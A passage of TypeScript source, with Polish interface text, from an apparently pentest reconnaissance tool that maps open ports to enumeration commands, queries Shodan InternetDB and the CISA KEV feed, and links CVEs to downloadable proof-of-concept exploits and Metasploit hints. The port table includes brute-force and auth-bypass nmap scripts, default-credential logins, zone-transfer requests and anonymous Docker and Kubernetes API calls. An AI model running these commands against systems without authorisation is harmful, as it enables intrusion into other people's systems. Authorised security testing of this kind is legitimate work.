  "Zdalny dostęp": "nmap -sV -Pn -p {port} {host} · nc -nv {host} {port}",
  "Bazy danych / cache": "nmap -sV -Pn -p {port} {host} · nc -nv {host} {port} · sprawdź, czy wymagane jest hasło",
  "DevOps / orkiestracja": "curl -sk http://{host}:{port}/version · curl -sk https://{host}:{port}/version · sprawdź anonimowy dostęp",
  "Windows / Active Directory": "nmap -Pn -p {port} --script smb-enum-shares,rdp-ntlm-info,ldap-rootdse {host}",
  "Pliki / udostępnianie": "nmap -Pn -p {port} --script ftp-anon,nfs-showmount {host} · smbclient -L //{host} -N",
  "Poczta": "nc -nv {host} {port} · wyślij EHLO/HELO i sprawdź banner, STARTTLS oraz open relay",
  "DNS / infrastruktura": "dig @{host} version.bind chaos txt · dig AXFR @{host} domena",
  "Proxy / VPN": "curl -x {host}:{port} http://example.com · sprawdź anonimowy dostęp i wersję",
  "Monitoring": "curl -sk http://{host}:{port}/metrics · sprawdź panele bez logowania",
  "Web / aplikacja": "curl -skI https://{host}:{port}/ · whatweb https://{host}:{port}/ · nmap -Pn -p {port} --script http-title,http-headers {host}",
  "Aplikacja / Java": "nmap -Pn -p {port} --script http-title,http-headers {host} · sprawdź konsolę administracyjną",
  "Aplikacja / IoT": "curl -sk http://{host}:{port}/ · sprawdź domyślne dane logowania i anonimowy publish",
  "Inne": "nmap -sV -Pn -p {port} {host}",
};
// Konkretne komendy dla najczęstszych usług — bardziej użyteczne niż wskazówka kategorii.
const PORT_COMMANDS: Record<number, string> = {
  21: "nmap -Pn -p {port} --script ftp-anon,ftp-syst {host} · curl -v ftp://{host}:{port}/",
  22: "ssh -v {host} -p {port} · nmap -Pn -p {port} --script ssh2-enum-algos,ssh-hostkey {host}",
  23: "nc -nv {host} {port} · nmap -Pn -p {port} --script telnet-encryption {host}",
  25: "nmap -Pn -p {port} --script smtp-commands,smtp-open-relay,smtp-enum-users {host} · swaks --to test@example.com --server {host}:{port}",
  53: "dig @{host} version.bind chaos txt · dig AXFR @{host} example.com · nmap -Pn -p {port} --script dns-recursion,dns-zone-transfer {host}",
  80: "whatweb http://{host}:{port}/ · curl -sI http://{host}:{port}/ · nmap -Pn -p {port} --script http-title,http-headers,http-methods {host}",
  110: "nmap -Pn -p {port} --script pop3-capabilities,pop3-brute {host} · openssl s_client -connect {host}:{port} -starttls pop3",
  111: "rpcinfo -p {host} · showmount -e {host} · nmap -Pn -p {port} --script rpcinfo {host}",
  123: "nmap -Pn -sU -p {port} --script ntp-monlist,ntp-info {host} · ntpq -p {host}",
  135: "nmap -Pn -p {port} --script msrpc-enum {host} · rpcclient -U '' -N {host}",
  139: "nmap -Pn -p {port} --script smb-enum-shares,smb-os-discovery,smb-security-mode {host} · smbclient -L //{host} -N",
  143: "nmap -Pn -p {port} --script imap-capabilities {host} · openssl s_client -connect {host}:{port} -starttls imap",
  161: "nmap -sU -Pn -p {port} --script snmp-info,snmp-brute,snmp-sysdescr {host} · snmpwalk -v2c -c public {host}",
  389: "nmap -Pn -p {port} --script ldap-rootdse,ldap-search {host} · ldapsearch -x -H ldap://{host}:{port} -s base",
  443: "whatweb https://{host}:{port}/ · curl -skI https://{host}:{port}/ · nmap -Pn -p {port} --script ssl-enum-ciphers,http-headers,http-title {host}",
  445: "nmap -Pn -p {port} --script smb-vuln-*,smb-enum-shares,smb-os-discovery {host} · smbclient -L //{host} -N",
  465: "openssl s_client -connect {host}:{port} -brief · nmap -Pn -p {port} --script smtp-commands,ssl-enum-ciphers {host}",
  587: "nmap -Pn -p {port} --script smtp-commands,smtp-open-relay {host} · swaks --to test@example.com --server {host}:{port} -tls",
  623: "nmap -sU -Pn -p {port} --script ipmi-info,ipmi-cipher-zero {host} · ipmitool -I lanplus -H {host} -U ADMIN -P ADMIN chassis status",
  636: "nmap -Pn -p {port} --script ssl-enum-ciphers,ldap-rootdse {host} · ldapsearch -x -H ldaps://{host}:{port} -s base",
  873: "nmap -Pn -p {port} --script rsync-list-modules {host} · rsync rsync://{host}:{port}/",
  993: "openssl s_client -connect {host}:{port} -brief · nmap -Pn -p {port} --script imap-capabilities,ssl-enum-ciphers {host}",
  995: "openssl s_client -connect {host}:{port} -brief · nmap -Pn -p {port} --script pop3-capabilities,ssl-enum-ciphers {host}",
  1080: "curl -x socks5://{host}:{port} http://example.com · nmap -Pn -p {port} --script socks-open-proxy {host}",
  1433: "nmap -Pn -p {port} --script ms-sql-info,ms-sql-empty-password,ms-sql-brute {host} · sqsh -S {host} -U sa",
  1521: "nmap -Pn -p {port} --script oracle-tns-version,oracle-sid-brute {host} · tnscmd10g version -h {host}",
  2049: "showmount -e {host} · nmap -Pn -p {port} --script nfs-showmount,nfs-ls,nfs-statfs {host}",
  2181: "nmap -Pn -p {port} --script zookeeper-info {host} · echo ruok | nc -w 2 {host} {port}",
  2375: "curl -s http://{host}:{port}/version · curl -s http://{host}:{port}/containers/json · docker -H tcp://{host}:{port} info",
  2379: "curl -sk https://{host}:{port}/version · curl -sk https://{host}:{port}/v2/keys/ · etcdctl --endpoints=https://{host}:{port} endpoint health",
  3306: "nmap -Pn -p {port} --script mysql-info,mysql-empty-password,mysql-brute {host} · mysql -h {host} -P {port} -u root",
  3389: "nmap -Pn -p {port} --script rdp-ntlm-info,rdp-enum-encryption,rdp-vuln-ms12-020 {host} · xfreerdp /v:{host}:{port}",
  5432: "nmap -Pn -p {port} --script pgsql-brute {host} · psql -h {host} -p {port} -U postgres",
  5900: "nmap -Pn -p {port} --script vnc-info,vnc-brute,realvnc-auth-bypass {host} · vncviewer {host}:{port}",
  5984: "curl -s http://{host}:{port}/_all_dbs · curl -s http://{host}:{port}/_utils/ · nmap -Pn -p {port} --script couchdb-databases,couchdb-stats {host}",
  6379: "redis-cli -h {host} -p {port} info · redis-cli -h {host} -p {port} config get dir · nmap -Pn -p {port} --script redis-info,redis-brute {host}",
  6443: "curl -sk https://{host}:{port}/version · curl -sk https://{host}:{port}/api/v1/namespaces · kubectl --server=https://{host}:{port} --insecure-skip-tls-verify get nodes",
  7001: "curl -sk https://{host}:{port}/console/login/LoginForm.jsp · nmap -Pn -p {port} --script http-title,http-headers {host}",
  8009: "nmap -Pn -p {port} --script ajp-methods,ajp-headers {host} · sprawdź Ghostcat (CVE-2020-1938)",
  8080: "curl -sI http://{host}:{port}/ · nmap -Pn -p {port} --script http-title,http-headers,http-methods {host}",
  8161: "curl -s http://{host}:{port}/admin/ · curl -s http://{host}:{port}/api/jolokia/version · domyślne admin/admin",
  8200: "curl -sk https://{host}:{port}/v1/sys/seal-status · curl -sk https://{host}:{port}/v1/sys/health",
  8500: "curl -s http://{host}:{port}/v1/catalog/nodes · curl -s http://{host}:{port}/v1/agent/members · nmap -Pn -p {port} --script http-title {host}",
  9000: "curl -sI http://{host}:{port}/ · curl -s http://{host}:{port}/api/status · sprawdź panel (Portainer/SonarQube/MinIO)",
  9042: "nmap -Pn -p {port} --script cassandra-info,cassandra-brute {host} · cqlsh {host} {port}",
  9090: "curl -s http://{host}:{port}/-/healthy · curl -s http://{host}:{port}/api/v1/targets · curl -s http://{host}:{port}/metrics",
  9092: "nmap -Pn -p {port} --script kafka-info {host} · kcat -b {host}:{port} -L",
  9200: "curl -s http://{host}:{port}/ · curl -s http://{host}:{port}/_cat/indices?v · curl -s http://{host}:{port}/_cluster/health",
  9300: "curl -s http://{host}:{port}/ · nmap -Pn -p {port} --script http-title {host}",
  9418: "git ls-remote git://{host}:{port}/repo.git · nmap -Pn -p {port} --script http-title {host}",
  10000: "curl -sk https://{host}:{port}/ · curl -sk https://{host}:{port}/session_login.cgi · panel Webmin",
  10250: "curl -sk https://{host}:{port}/pods · curl -sk https://{host}:{port}/metrics · kubelet API — sprawdź anonimowy dostęp",
  11211: "nmap -Pn -p {port} --script memcached-info {host} · printf 'stats\\r\\n' | nc {host} {port}",
  15672: "curl -s http://{host}:{port}/api/overview · curl -s http://{host}:{port}/ · domyślne guest/guest",
  27017: "nmap -Pn -p {port} --script mongodb-info,mongodb-databases {host} · mongosh 'mongodb://{host}:{port}'",
  61616: "nmap -Pn -p {port} --script http-title {host} · sprawdź panel ActiveMQ i domyślne konto admin/admin",
};
const COMMON_PORT_NUMBERS = new Set<number>([21, 22, 23, 25, 53, 80, 110, 143, 443, 445, 465, 587, 993, 995, 1433, 1521, 3306, 3389, 5432, 5900, 6379, 8080, 8443, 9200, 27017]);
const shodanCache = new Map<string, Promise<{ status: number; data: any } | null>>();
async function probeShodan(ip: string, facts: Facts, out: Card[]) {
  let cached = shodanCache.get(ip);
  if (!cached) {
    cached = (async () => {
      try {
        const res = await fetchWithTimeout(`https://internetdb.shodan.io/${encodeURIComponent(ip)}`, 5000);
        if (res.status === 404) return { status: 404, data: null };
        if (!res.ok) return null;
        return { status: res.status, data: await res.json().catch(() => null) };
      } catch { return null; }
    })();
    shodanCache.set(ip, cached);
  }
  const got = await cached;
  if (!got) return;
  if (got.status === 404) {
    out.push({ title: "Shodan InternetDB", rows: [
      { k: "Info", v: "Brak danych w Shodan InternetDB dla tego IP — host nie był widziany w publicznych skanach lub jest filtrowany." },
      { k: "Link", v: `<a class="ext" href="https://www.shodan.io/host/${esc(encodeURIComponent(ip))}" target="_blank" rel="noopener noreferrer">Shodan — pełny raport</a>`, html: true },
      { k: "Interpretacja", v: "Brak wyniku nie oznacza, że host nie ma otwartych portów. InternetDB to pasywna migawka danych z crawlerów Shodana, a nie skan na żywo." },
    ] });
    return;
  }
  const d = got.data;
  if (!d) return;
  const ports: number[] = Array.isArray(d.ports) ? d.ports.map(Number).filter(Number.isFinite).sort((a: number, b: number) => a - b) : [];
  const vulns: string[] = Array.isArray(d.vulns) ? uniq(d.vulns.map((x: unknown) => String(x).toUpperCase())) : [];
  const hosts: string[] = Array.isArray(d.hostnames) ? d.hostnames.map(String) : [];
  const cpes: string[] = Array.isArray(d.cpes) ? d.cpes.map(String) : [];
  const tags: string[] = Array.isArray(d.tags) ? d.tags.map(String) : [];
  const categoryMap = new Map<string, number[]>();
  for (const p of ports) {
    const cat = portInfo(p).category;
    if (!categoryMap.has(cat)) categoryMap.set(cat, []);
    categoryMap.get(cat)!.push(p);
  }
  const categoryText = Array.from(categoryMap.entries())
    .sort((a, b) => b[1].length - a[1].length)
    .map(([cat, list]) => `${cat}: ${list.map(portLabel).join(", ")}`).join("\n");
  const riskyPorts = ports.filter(p => ["critical", "high"].includes(portInfo(p).risk));
  const riskyText = riskyPorts.map(p => `${portLabel(p)} — ${portInfo(p).note}`).join("\n") || "Brak portów sklasyfikowanych jako krytyczne/wysokie w rejestrze skanera.";
  const tagLines = tags.map(tag => {
    const meta = SHODAN_TAG_INFO[tag];
    return `${tag}${meta ? ` — ${meta.info}${meta.risk ? ` ${sevBadge(meta.risk)}` : ""}` : ""}`;
  });
  const riskyTags = tags.filter(tag => SHODAN_TAG_INFO[tag]?.risk);
  facts.shodanTags = tags;
  facts.shodanRisks = uniq(riskyTags);
  facts.shodanTagDetails = tagLines;
  if (riskyTags.length) addRisk(facts, ...riskyTags.map(tag => `Shodan:${tag}`));
  const tagText = tagLines.join("\n") || "—";
  const tagRiskText = riskyTags.length
    ? riskyTags.map(tag => `${tag} — ${SHODAN_TAG_INFO[tag]?.info || "sygnał Shodana"} ${sevBadge(SHODAN_TAG_INFO[tag]?.risk || "info")}`).join("\n")
    : "Brak tagów wskazujących bezpośrednio na kompromitację, podatność lub nietypową ekspozycję.";
  const cveLinks = vulns.slice(0, 15).map(id => esc(id)).join(", ");
  const parsedCpes = cpes.map(cpe => {
    const parsed = parseCpe(cpe);
    const tokens = cpeTokens(cpe);
    return parsed ? `${parsed.product}${parsed.version ? ` ${parsed.version}` : ""}${tokens ? ` [${tokens.vendor}:${tokens.product}]` : ""}` : cpe;
  });
  const cpeVendors = new Map<string, number>();
  const cpeProducts = new Map<string, number>();
  for (const cpe of cpes) {
    const parsed = parseCpe(cpe);
    const tokens = cpeTokens(cpe);
    if (tokens?.vendor) cpeVendors.set(tokens.vendor, (cpeVendors.get(tokens.vendor) || 0) + 1);
    if (parsed) cpeProducts.set(parsed.product, (cpeProducts.get(parsed.product) || 0) + 1);
  }
  const cpeLinks = cpes.slice(0, 20).map(cpe => {
    const parsed = parseCpe(cpe);
    const label = parsed ? `${parsed.product}${parsed.version ? ` ${parsed.version}` : ""}` : cpe;
    return `${esc(label)} (${esc(cpe)})`;
  });
  const unknownPorts = ports.filter(p => !PORT_SERVICES[p]);
  const hostLinks = hosts.slice(0, 30).map(h => linkHtml(`https://www.shodan.io/search?query=${encodeURIComponent(`hostname:"${h}"`)}`, h));
  const cmdHost = facts.hostname || (ip.includes(":") ? `[${ip}]` : ip);
  const portTests = riskyPorts.slice(0, 8).map(p => {
    const meta = portInfo(p);
    const hint = PORT_COMMANDS[p] || PORT_TEST_HINTS[meta.category] || PORT_TEST_HINTS["Inne"];
    return `${portLabel(p)} — ${hint.replace(/\{port\}/g, String(p)).replace(/\{host\}/g, cmdHost)}`;
  });
  const recommendations: string[] = [];
  if (tags.includes("compromised") || tags.includes("c2")) recommendations.push("Host ma tagi kompromitacji/C2 — potraktuj jak potencjalnie zainfekowany: sprawdź procesy, autostart, połączenia wychodzące i ruch do znanych C2.");
  if (tags.includes("vuln") || tags.includes("eol") || tags.includes("eol-os")) recommendations.push("Shodan oznaczył podatny lub przestarzały (EOL) banner — potwierdź wersję aktywnym skanem (nmap -sV) i zaplanuj aktualizację (patch).");
  if (tags.includes("database") || tags.includes("devops")) recommendations.push("Eksponowana baza danych lub usługa DevOps — sprawdź uwierzytelnianie i ogranicz dostęp do sieci wewnętrznej/VPN lub listy dozwolonych adresów (allowlisty).");
  if (tags.includes("honeypot")) recommendations.push("Możliwy honeypot — wyniki mogą być celowo fałszywe; nie wyciągaj wniosków bez weryfikacji.");
  if (!recommendations.length) recommendations.push("Brak krytycznych tagów. Potwierdź porty własnym skanem i sprawdź, czy każda usługa musi być publiczna.");
  const riskCounts: Record<PortRisk, number> = { critical: 0, high: 0, medium: 0, low: 0, info: 0 };
  const detailedPorts = ports.map(p => {
    const meta = portInfo(p);
    riskCounts[meta.risk]++;
    return { p, meta };
  }).sort((a, b) => PORT_RISK_ORDER.indexOf(a.meta.risk) - PORT_RISK_ORDER.indexOf(b.meta.risk) || a.p - b.p);
  const highRiskPct = ports.length ? Math.round(((riskCounts.critical + riskCounts.high) / ports.length) * 100) : 0;
  const riskSummary = `${ports.length} portów · ${PORT_RISK_LABEL.critical}: ${riskCounts.critical} · ${PORT_RISK_LABEL.high}: ${riskCounts.high} · ${PORT_RISK_LABEL.medium}: ${riskCounts.medium} · ${PORT_RISK_LABEL.low}: ${riskCounts.low} · ${PORT_RISK_LABEL.info}: ${riskCounts.info} · ${highRiskPct}% portów o podwyższonym ryzyku${riskCounts.critical ? " · ⚠️ obecne porty krytyczne" : ""}`;
  const detailedPortText = detailedPorts.map(e =>
    `${e.p}/tcp · ${e.meta.service} · ${e.meta.category} · ${PORT_RISK_LABEL[e.meta.risk]}\n   ${e.meta.note}`
  ).join("\n");
  const categories = new Set(ports.map(p => portInfo(p).category));
  const profile: string[] = [];
  if ([...categories].some(c => ["Web / aplikacja", "Aplikacja / Java", "Aplikacja / IoT", "Proxy / VPN"].includes(c)) || tags.includes("http") || tags.includes("ssl")) profile.push("web / aplikacja");
  if (categories.has("Bazy danych / cache")) profile.push("ekspozycja bazy danych / cache");
  if (categories.has("Zdalny dostęp") || categories.has("Windows / Active Directory")) profile.push("zdalny dostęp / administracja");
  if (categories.has("Poczta")) profile.push("serwer poczty");
  if (categories.has("DevOps / orkiestracja")) profile.push("DevOps / kontenery / orkiestracja");
  if (categories.has("Pliki / udostępnianie")) profile.push("udostępnianie plików");
  if (categories.has("Monitoring")) profile.push("monitoring / metryki");
  if (tags.includes("iot") || categories.has("Aplikacja / IoT")) profile.push("IoT / urządzenie embedded");
  if (tags.includes("ics")) profile.push("system przemysłowy ICS/SCADA");
  if (tags.includes("mail")) profile.push("usługa pocztowa (tag)");
  if (tags.includes("dns")) profile.push("usługa DNS (tag)");
  if (tags.includes("vpn")) profile.push("VPN (tag)");
  const shodanHost = facts.hostname || (ip.includes(":") ? `[${ip}]` : ip);
  const shodanWebUrls = detailedPorts.filter(e => isHttpPort(e.p)).map(e => {
    const scheme = isTlsPort(e.p) ? "https" : "http";
    const defaultPort = (scheme === "https" && e.p === 443) || (scheme === "http" && e.p === 80);
    return `${scheme}://${shodanHost}${defaultPort ? "" : `:${e.p}`}`;
  });
  const adminExposure = detailedPorts.filter(e => ["Zdalny dostęp", "Windows / Active Directory", "DevOps / orkiestracja"].includes(e.meta.category));
  const dataExposure = detailedPorts.filter(e => ["Bazy danych / cache", "Pliki / udostępnianie"].includes(e.meta.category));
  const relatedHosts = facts.hostname && facts.baseDomain ? hosts.filter(h => h === facts.hostname || h.endsWith(`.${facts.baseDomain}`)) : [];
  const rows: Row[] = [
    { k: "Adres", v: ip },
    { k: "Porty", v: ports.length ? `${ports.length}: ${ports.map(portLabel).join(", ")}` : "Brak portów w odpowiedzi InternetDB." },
  ];
  if (ports.length) rows.push({ k: "Ryzyko portów", v: riskSummary });
  if (profile.length) rows.push({ k: "Profil hosta (na podstawie portów/tagów)", v: profile.join(" · ") });
  if (detailedPortText) rows.push({ k: "Porty szczegółowo (usa/funkcja/ryzyko)", v: detailedPortText });
  if (shodanWebUrls.length) rows.push({ k: "Adresy web", v: shodanWebUrls.map(u => linkHtml(u, u)).join(" · "), html: true });
  if (adminExposure.length) rows.push({ k: "Ekspozycja administracyjna", v: adminExposure.map(e => `${e.p}/tcp ${e.meta.service} — ${e.meta.note}`).join("\n") });
  if (dataExposure.length) rows.push({ k: "Ekspozycja danych / plików", v: dataExposure.map(e => `${e.p}/tcp ${e.meta.service} — ${e.meta.note}`).join("\n") });
  if (categoryText) rows.push({ k: "Porty wg kategorii", v: categoryText });
  if (riskyText) rows.push({ k: "Ekspozycja krytyczna / wysoka", v: riskyText });
  rows.push({ k: "Hostnames", v: hosts.length ? `${hosts.length} nazw${relatedHosts.length ? ` (powiązane z domeną celu: ${relatedHosts.length})` : ""}:\n${hosts.map(h => `• ${h}${relatedHosts.includes(h) ? " · powiązana" : ""}`).join("\n")}${hostLinks.length ? `\nShodan: ${hostLinks.join(" · ")}` : ""}` : "—", html: hosts.length > 0 });
  rows.push({ k: "Tagi Shodan", v: tagText, html: tagLines.length > 0 });
  rows.push({ k: "Ryzyko z tagów", v: tagRiskText, html: true });
  if (tags.length) rows.push({ k: "Tagi — wyszukiwanie Shodan", v: tags.map(t => linkHtml(`https://www.shodan.io/search?query=${encodeURIComponent(`ip:${ip} tag:${t}`)}`, `tag:${t}`)).join(" · "), html: true });
  rows.push({ k: "CVE (Shodan)", v: vulns.length ? `${vulns.length} CVE · ${cveLinks}` : "Brak CVE w InternetDB.", html: vulns.length > 0 });
  rows.push({ k: "CPE / produkty", v: parsedCpes.join("\n") || "—" });
  if (cpeVendors.size || cpeProducts.size) rows.push({ k: "CPE — vendor / product", v: `vendor: ${Array.from(cpeVendors.entries()).sort((a, b) => b[1] - a[1]).map(([v, n]) => `${v} (${n})`).join(", ") || "—"}\nproduct: ${Array.from(cpeProducts.entries()).sort((a, b) => b[1] - a[1]).map(([v, n]) => `${v} (${n})`).join(", ") || "—"}` });
  if (cpeLinks.length) rows.push({ k: "CPE — weryfikacja NVD / Shodan", v: cpeLinks.join("\n") + "\nCPE to katalogowa sygnatura produktu (fingerprint); wersję i podatność potwierdź aktywnym skanem, zanim uznasz je za rzeczywiste.", html: true });
  if (unknownPorts.length) rows.push({ k: "Porty bez rozpoznanej usługi", v: `${unknownPorts.join(", ")}\nNumery spoza mapy skanera — sprawdź banner (nmap -sV) i nie zakładaj usługi na podstawie samego numeru.` });
  if (portTests.length) rows.push({ k: "Szybkie testy (dla pentestera)", v: portTests.join("\n") });
  rows.push({ k: "Rekomendacja", v: recommendations.join("\n") });
  rows.push({ k: "Linki", v: [linkHtml(`https://www.shodan.io/host/${ip}`, "Shodan"), linkHtml(`https://search.censys.io/hosts/${ip}`, "Censys"), linkHtml(`https://viz.greynoise.io/ip/${ip}`, "GreyNoise"), linkHtml(`https://urlscan.io/ip/${ip}`, "URLScan"), linkHtml(`https://www.virustotal.com/gui/ip-address/${ip}`, "VirusTotal")].join(" · "), html: true });
  rows.push({ k: "Interpretacja", v: "InternetDB to pasywna, publiczna migawka danych z crawlerów Shodana. Porty mogą być nieaktualne lub niepełne; CVE pochodzą z dopasowania bannerów, a nie z aktywnego testu. Tagi są heurystyczne — np. „honeypot” oznacza podejrzenie, a „compromised” historyczny sygnał, nie werdykt. Traktuj wynik jako wskazówkę do weryfikacji własnym skanem." });
  out.push({ title: "Shodan InternetDB", rows });
  if (ports.length) {
    facts.openPorts = uniq([...(facts.openPorts || []), ...ports]).sort((a, b) => a - b);
    const details: PortSvc[] = ports.map((p: number) => ({ port: p, service: PORT_SERVICES[p] || "nieznana", source: "Shodan InternetDB" }));
    facts.portDetails = [...(facts.portDetails || []), ...details.filter(d => !(facts.portDetails || []).some(x => x.port === d.port))];
  }
  if (vulns.length) {
    facts.cves = uniq([...(facts.cves ?? []), ...vulns]);
    addRisk(facts, `CVE×${facts.cves.length}`);
  }
  if (hosts.length) {
    facts.hostnames = uniq([...(facts.hostnames || []), ...hosts]);
    if (facts.hostname) {
      const base = facts.baseDomain || baseDomainOf(facts.hostname);
      const related = hosts.filter(h => h === facts.hostname || h.endsWith(`.${base}`));
      if (related.length) facts.discoveredSubdomains = pushUnique(facts.discoveredSubdomains, related);
    }
    setIfEmpty(facts, "ptr", hosts[0]);
  }
  if (cpes.length) {
    facts.cpes = uniq([...(facts.cpes || []), ...cpes]);
    for (const cpe of cpes) {
      const parsed = parseCpe(cpe);
      if (parsed) addTech(facts, { name: parsed.product, version: parsed.version, category: "Katalog produktów Shodan (CPE)", source: `InternetDB · CPE: ${cpe}` });
    }
  }
}
/** Wzbogacenie karty Shodan InternetDB po etapie CVE/exploitów: CVSS/EPSS/KEV, opis, PoC, CPE→CVE→exploit i komendy weryfikacji. */
function enrichShodanCard(facts: Facts, cards: Card[]): void {
  const card = cards.find(c => c.title === "Shodan InternetDB");
  if (!card) return;
  const cveRow = card.rows.find(r => r.k === "CVE (Shodan)")?.v || "";
  const shodanIds = uniq([...cveRow.matchAll(/CVE-\d{4}-\d+/gi)].map(m => m[0].toUpperCase()));
  const ids = shodanIds.length ? shodanIds : uniq((facts.cves || []).filter(id => /^CVE-\d{4}-\d+$/i.test(id)).map(id => id.toUpperCase()));
  const metaOf = (id: string) => (facts.cveDetails || []).find(c => c.id.toUpperCase() === id.toUpperCase());
  const host = facts.hostname || facts.ip || "<host>";
  if (ids.length) {
    const sorted = ids.slice().sort((a, b) => {
      const ma = metaOf(a), mb = metaOf(b);
      return ((mb?.kev ? 1 : 0) - (ma?.kev ? 1 : 0)) || ((mb?.cvss || 0) - (ma?.cvss || 0)) || ((mb?.epss || 0) - (ma?.epss || 0));
    });
    const lines = sorted.slice(0, 20).map(id => {
      const m = metaOf(id);
      const bits = [
        m?.kev ? "🔥 KEV (aktywnie wykorzystywane)" : "",
        m?.cvss !== undefined ? `CVSS ${m.cvss}${m.severity ? ` (${m.severity})` : ""}` : "",
        m?.epss !== undefined ? `EPSS ${(m.epss * 100).toFixed(2)}%${m.percentile !== undefined ? ` (percentyl ${(m.percentile * 100).toFixed(1)}%)` : ""}` : "",
        m?.cwe ? m.cwe : "",
        m?.published ? `publikacja ${String(m.published).slice(0, 10)}` : "",
      ].filter(Boolean);
      const title = m?.title ? ` — ${esc(m.title.slice(0, 240))}` : "";
      const links = (facts.exploitPoCs?.[id] || []).slice(0, 4).map(l => `${linkHtml(exploitDownloadHref(l.url), `⤓ ${l.label}`)} <span class="muted">(${esc(l.source)})</span>${msfUseHint(l.url, host)}`).join(" · ");
      const poc = links || `brak zweryfikowanego PoC w tej sesji — sprawdź wyszukiwarki: ${cveSearchLinksHtml(id)}`;
      const extra = [
        linkHtml(`https://nvd.nist.gov/vuln/detail/${encodeURIComponent(id)}`, "NVD"),
        linkHtml(`https://www.cve.org/CVERecord?id=${encodeURIComponent(id)}`, "CVE.org"),
        linkHtml(`https://www.cisa.gov/known-exploited-vulnerabilities-catalog?search_api_fulltext=${encodeURIComponent(id)}`, "CISA KEV"),
        linkHtml(`https://api.first.org/data/v1/epss?cve=${encodeURIComponent(id)}`, "EPSS API"),
      ].join(" · ");
      return `<b>${esc(id)}</b>${title}<br>&nbsp;&nbsp;${bits.join(" · ") || "brak metadanych CVSS/EPSS w tej sesji (NVD/CIRCL mogły nie odpowiedzieć)"}<br>&nbsp;&nbsp;✅ <b>PoC:</b> ${poc}<br>&nbsp;&nbsp;🔗 ${extra}`;
    });
    upsertRow(card, "🧠 CVE z Shodana — opis, CVSS, EPSS, KEV i priorytet (pełny kontekst)", lines.join("<br>"), true);
    const burp = sorted.slice(0, 10).map(id => {
      const m = metaOf(id);
      const links = facts.exploitPoCs?.[id] || [];
      const tip = links.length ? burpTipFor(links[0], `${m?.title || ""} ${(m?.description || "").slice(0, 300)}`) : "Burp: potwierdź wersję usługi w Repeaterze (nagłówek lub treść odpowiedzi), a następnie odtwórz żądanie z PoC 1:1 w Repeaterze; Intruder uruchamiaj tylko na parametrze wskazanym w PoC (w granicach RoE).";
      return `• ${id}${m?.kev ? " 🔥KEV" : ""}${m?.cvss !== undefined ? ` CVSS ${m.cvss}` : ""} — ${tip}`;
    });
    upsertRow(card, "🧪 CVE z Shodana — jak testować w Burp (per CVE → akcja → dowód)", `${burp.join("\n")}\nDowód: żądanie i odpowiedź z Repeatera + czas + banner wersji usługi; przy KEV dołącz wynik działania modułu MSF (check), jeśli moduł istnieje.`, false);
  }
  {
    const cpeTechs: Tech[] = [];
    for (const cpe of facts.cpes || []) {
      const p = parseCpe(cpe);
      if (p?.version) cpeTechs.push({ name: p.product.replace(/_/g, " "), version: p.version, source: "CPE" });
    }
    if (cpeTechs.length) {
      const seenKey = new Set<string>();
      const lines = cpeTechs.filter(t => { const k = `${t.name} ${t.version}`.toLowerCase(); if (seenKey.has(k)) return false; seenKey.add(k); return true; }).slice(0, 15).map(t => {
        const cveIds = techCveIds(facts, t);
        const direct: ExploitLink[] = [];
        const seenUrl = new Set<string>();
        for (const l of facts.versionExploits?.[`${t.name} ${t.version}`.toLowerCase()] || []) { if (!seenUrl.has(l.url)) { seenUrl.add(l.url); direct.push(l); } }
        for (const id of cveIds) for (const l of facts.exploitPoCs?.[id.toUpperCase()] || []) { if (!seenUrl.has(l.url)) { seenUrl.add(l.url); direct.push(l); } }
        const dl = direct.slice(0, 5).map(l => `${linkHtml(exploitDownloadHref(l.url), `⤓ ${l.label}`)} <span class="muted">(${esc(l.source)})</span>${msfUseHint(l.url, host)}`).join(" · ");
        const search = exploitSearchLinksFor(t.name, t.version).slice(0, 6).map(l => linkHtml(l.url, l.source)).join(" · ");
        const cves = cveIds.length ? cveIds.slice(0, 8).map(id => { const m = metaOf(id); return `${esc(id)}${m?.kev ? " 🔥KEV" : ""}${m?.cvss !== undefined ? ` (CVSS ${m.cvss})` : ""}`; }).join(", ") : "brak dopasowanych CVE w tej sesji";
        return `<b>${esc(t.name)} ${esc(t.version)}</b> — CVE: ${cves}<br>&nbsp;&nbsp;${dl ? `✅ <b>PoC:</b> ${dl}` : "⚠️ brak zweryfikowanego PoC dla tego CPE w tej sesji — potwierdź wersję i sprawdź wyszukiwarki poniżej"}<br>&nbsp;&nbsp;🔎 ${search}`;
      });
      upsertRow(card, "🎯 CPE z Shodana → CVE → gotowe PoC (pobrania) → wyszukiwarki", lines.join("<br>"), true);
    }
  }
  {
    const ipS = facts.ip || "<ip>";
    const ports = (facts.openPorts || []).slice(0, 40).join(",") || "80,443";
    const cmds = [
      `nmap -sV -sC -Pn -p ${ports} ${host}${host === ipS ? "" : ` (IP: ${ipS})`}`,
      `nmap -Pn -p ${ports} --script http-title,http-headers,http-methods,ssl-cert ${host}`,
      `curl -skI https://${host}/ · curl -skI http://${ipS}/ · whatweb https://${host}/`,
      `Shodan (pełne dane): https://www.shodan.io/host/${encodeURIComponent(ipS)} · Censys: https://search.censys.io/hosts/${encodeURIComponent(ipS)}`,
    ];
    upsertRow(card, "⌨️ Weryfikacja Shodana na żywo (banner → wersja → CVE/PoC → dowód)", `${cmds.join("\n")}\nShodan InternetDB to pasywna migawka — każdy port i CVE potwierdź własnym skanem w granicach RoE (najpierw banner, bez agresywnych skryptów).`);
  }
}
/** CISA KEV — pełny, publiczny feed (JSON, bez klucza). Cache w pamięci między skanami; dopasowanie po CVE ID. */
let cachedKevFeed: Map<string, { due?: string; added?: string; ransomware?: string; vendor?: string; product?: string; name?: string }> | null = null;
let cachedKevFeedAt = 0;
async function getKevFeed(): Promise<Map<string, { due?: string; added?: string; ransomware?: string; vendor?: string; product?: string; name?: string }>> {
  if (cachedKevFeed && Date.now() - cachedKevFeedAt < 6 * 60 * 60 * 1000) return cachedKevFeed;
  const map = new Map<string, { due?: string; added?: string; ransomware?: string; vendor?: string; product?: string; name?: string }>();
  try {
    const res = await fetchWithTimeout("https://www.cisa.gov/sites/default/files/feeds/known_exploited_vulnerabilities.json", 20_000);
    if (res.ok) {
      const data: any = await res.json();
      for (const v of Array.isArray(data?.vulnerabilities) ? data.vulnerabilities : []) {
        const id = String(v?.cveID || "").toUpperCase();
        if (!/^CVE-\d{4}-\d+$/.test(id)) continue;
        map.set(id, {
          added: v?.dateAdded ? String(v.dateAdded) : undefined,
          due: v?.dueDate ? String(v.dueDate) : undefined,
          ransomware: v?.knownRansomwareCampaignUse && !/^unknown$/i.test(String(v.knownRansomwareCampaignUse)) ? String(v.knownRansomwareCampaignUse) : undefined,
